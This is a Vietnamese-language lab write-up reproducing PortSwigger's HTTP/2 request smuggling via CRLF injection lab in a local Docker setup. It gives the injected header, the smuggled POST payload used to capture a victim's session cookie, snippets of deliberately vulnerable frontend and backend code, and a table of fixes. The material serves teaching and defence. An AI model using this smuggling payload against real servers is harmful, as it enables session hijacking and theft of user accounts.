# Lab: HTTP/2 request smuggling qua CRLF injection (Bản tiếng Việt)

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện white-box (Python + h2 + Docker, front-end H2 / back-end H1)
>
> **Lab gốc:** https://portswigger.net/web-security/request-smuggling/h2/request-smuggling-via-crlf-injection
> **Mục tiêu:** khai thác việc front-end HTTP/2 downgrade xuống HTTP/1.1 mà **không sanitize giá trị header**, smuggle một request trên connection back-end dùng chung, đánh cắp session cookie của victim từ danh sách recent-searches bị reflect, rồi dùng nó để vào `/my-account`.

Bản tái hiện white-box: front-end terminate HTTP/2 và downgrade từng request xuống HTTP/1.1 trên một connection back-end **dùng chung**. Lỗ hổng là việc ghi **giá trị header verbatim** — HTTP/2 (hpack) cho phép `\r\n` bên trong header value, nên attacker chèn `\r\nTransfer-Encoding: chunked` vào value của một header. Front-end *cũng* tự thêm `Content-Length` cho body của nó, tạo ra **desync CL.TE** ở back-end: chunk `0\r\n\r\n` kết thúc body sớm, và toàn bộ byte sau đó được parse thành **request tiếp theo** trên connection dùng chung — chính là request của victim.

---

## 1. Chạy nhanh

```bash
docker compose up --build
```

| Service | URL | Vai trò |
|---|---|---|
| `vuln-frontend` | http://localhost:6420 (HTTP/2) | **Front-end H2 lỗ hổng** — downgrade verbatim (lỗ hổng CRLF) |
| `secure-frontend` | http://localhost:6421 (HTTP/2) | **Front-end đã fix** — strip CRLF, bỏ TE, ép CL |
| `backend` | nội bộ (`:6430`) | Back-end HTTP/1.1, connection dùng chung, recent-searches theo session |
| `backend-secure` | nội bộ (`:6431`) | back-end tương tự cho secure front-end |

Không Docker: `python backend.py` + `python frontend.py` (Python ≥ 3.11, `pip install h2`).

Verify toàn bộ chuỗi tấn công:

```bash
cd tests && python verify_h2_crlf_smuggling.py
# RESULT: SOLVED (11 passed, 0 failed)
```

---

## 2. Bài lab dạy gì

HTTP/2 là binary và **không** dùng `\r\n` để phân tách header — hpack encode chúng. Điều đó nghĩa là `\r\n` bên trong một header *value* là hợp lệ trên wire HTTP/2. Khi front-end downgrade H2 → H1 bằng cách ghi header verbatim, các byte `\r\n` đó trở thành **CRLF thật trên wire HTTP/1.1** — tức là chèn header/request-line.

```
Header HTTP/2:   foo: bar\r\nTransfer-Encoding: chunked
                 ↓ downgrade (verbatim)
Wire HTTP/1.1:   foo: bar
                 Transfer-Encoding: chunked      ← header thật bị chèn
                 Content-Length: <n>             ← CL của chính front-end
                 ↓ back-end ưu tiên TE chunked
                 desync CL.TE
```

Front-end gửi body theo `Content-Length`, nhưng back-end parse body theo **chunked**. Một chunk `0\r\n\r\n` kết thúc body ngay lập tức, và các byte còn lại nằm trong socket buffer để parse thành **request tiếp theo** trên connection keep-alive. Vì front-end dùng **connection back-end dùng chung**, "request tiếp theo" đó thuộc về ai gửi tiếp theo — victim bot.

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — xác nhận recent searches gắn với session

Search vài lần, rồi gửi lại `POST /` mà không có session cookie: danh sách recent-searches bị reset, chứng tỏ nó gắn với `session`.

### Bước 2 — vector smuggling (chỉ có ở H2)

Trong một request HTTP/2, thêm một header tùy ý có **value** kết thúc bằng `\r\n` rồi một dòng header thứ hai:

```
Name:  foo
Value: bar\r\n
       Transfer-Encoding: chunked
```

Body (theo góc nhìn chunked của back-end):

```
0\r\n\r\n
POST / HTTP/1.1\r\n
Host: localhost\r\n
Cookie: session=<ATTACKER>\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 800\r\n
\r\n
search=x
```

`0\r\n\r\n` kết thúc chunked body. Smuggled `POST /` với `Content-Length: 800` trở thành request tiếp theo trên connection dùng chung và **nuốt tối đa 800 byte** những gì theo sau — bao gồm request line và header `Cookie` của request tiếp theo của victim.

### Bước 3 — victim duyệt web

Victim bot vào `GET /` mỗi 15 giây kèm `session` cookie của nó. Các byte đó rơi vào trong body 800 byte của smuggled POST. Back-end lưu raw body đó thành "search" của attacker.

### Bước 4 — đọc dữ liệu bị leak

Attacker refresh trang chủ. Danh sách **recent searches** giờ chứa request line + `Cookie: session=<VICTIM>`. Lấy victim cookie ra.

### Bước 5 — dùng cookie đánh cắp

`GET /my-account` với `Cookie: session=<VICTIM>` → trang account → **solved**.

Transcript thô: [evidence/raw-verify-transcript.txt](evidence/raw-verify-transcript.txt)

```
[OK] Attacker login trả về 200 kèm session cookie
[OK] Attacker search 200 / bị reflect
[OK] Tạo session cho victim (bot)
[OK] Request smuggle (CL.TE desync) nhận được response
[OK] Victim GET / đã được gửi (response có thể bị desync)
[OK] Cookie session của victim bị leak trong recent searches của attacker
[OK] GET /my-account bằng cookie đánh cắp -> 200 trang account
[OK] Secure FE trả lời bình thường / không desync
RESULT: SOLVED (11 passed, 0 failed)
```

---

## 4. White-box: code lỗ hổng trông thế nào

Toàn bộ trong [`frontend.py`](frontend.py) + [`backend.py`](backend.py).

**Sink — ghi header verbatim khi downgrade** (`frontend.py` → `build_http1_request`):

```python
for h in headers:
    name, value = h[0], h[1]
    # LỖ HỔNG: CRLF trong value KHÔNG bị strip
    lines.append(f'{name}: {value}\r\n')
if body:
    lines.append(f'Content-Length: {len(body)}\r\n')   # FE luôn thêm CL
```

**Desync** (`backend.py` → `_read_body`): khi có cả `Content-Length` và `Transfer-Encoding: chunked`, back-end ưu tiên **TE chunked**:

```python
if te and 'chunked' in te.lower():
    # parse chunked; chunk 0 kết thúc body; phần thừa ở lại socket
```

**Gadget leak** (`backend.py` → `do_POST`): nếu body parse được chứa `HTTP/1.1` mà không có param `search`, raw text bị smuggle (gồm cả dòng `Cookie:` của victim) được lưu làm search query và reflect trong recent searches.

**Connection dùng chung** (`frontend.py`): một socket back-end (`_be_sock`) có lock, tái dùng cho mọi client — nên các byte bị smuggle được tiêu thụ bởi request của *client tiếp theo*.

**Luồng tấn công:**

```
attacker (H2)                          back-end (:6430) shared conn
   │  POST /  foo: bar\r\nTE:chunked
   │  body: 0\r\n\r\n + smuggled POST (CL=800)
   ▼
   downgrade verbatim → có cả CL và TE
   → parse chunked kết thúc ở chunk 0
   → smuggled POST thành request tiếp theo, body=800
   │
   ▼  victim GET / rơi vào trong body 800 byte
   → back-end lưu request line + Cookie của victim thành "search" của attacker
   ▼
attacker GET / → recent searches chứa cookie victim → /my-account
```

---

## 5. Cách khắc phục

| Tầng | Hành vi lỗ hổng | Khắc phục |
|---|---|---|
| H2 front-end | ghi giá trị header verbatim khi downgrade | **strip `\r`/`\n` khỏi tên header, giá trị, và `:path`** trước khi ghi H1 (xem [`secure-frontend.py`](secure-frontend.py)) |
| H2 front-end | forward `Transfer-Encoding` của client khi downgrade | **bỏ hẳn TE**, ép một `Content-Length` duy nhất |
| Back-end | ưu tiên TE hơn CL khi có cả hai | từ chối request có cả CL và TE (RFC 7230 §3.3.3) |
| Connection pool | connection back-end keep-alive dùng chung | dùng một upstream connection riêng cho mỗi client, hoặc ghép request/response chặt chẽ |

Tăng cường cho production:

- Sanitize mọi header khi downgrade protocol (H2→H1, H2→H1 qua CONNECT, v.v.).
- Không bao giờ forward hop-by-hop headers (`Connection`, `Transfer-Encoding`, `TE`, `Upgrade`) qua proxy.
- Ưu tiên HTTP/2 end-to-end; nếu phải downgrade, chuẩn hóa về một header framing duy nhất.
- Ở back-end, từ chối request mơ hồ (có cả CL và TE).

---

## 6. Checklist học tập

- [ ] Giải thích vì sao `\r\n` hợp lệ trong HTTP/2 header value nhưng thành injection khi downgrade H1.
- [ ] Giải thích desync CL.TE do chính `Content-Length` của front-end + `Transfer-Encoding: chunked` bị chèn.
- [ ] Truy vết cách connection back-end dùng chung khiến prefix bị smuggle "nuốt" request của victim.
- [ ] Lấy được victim cookie từ recent-searches bị reflect và vào `/my-account`.
- [ ] Giải thích vì sao secure front-end (strip CRLF + bỏ TE + ép CL) chặn được cùng payload.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [HTTP/2 request smuggling via CRLF injection](https://portswigger.net/web-security/request-smuggling/h2/request-smuggling-via-crlf-injection).*
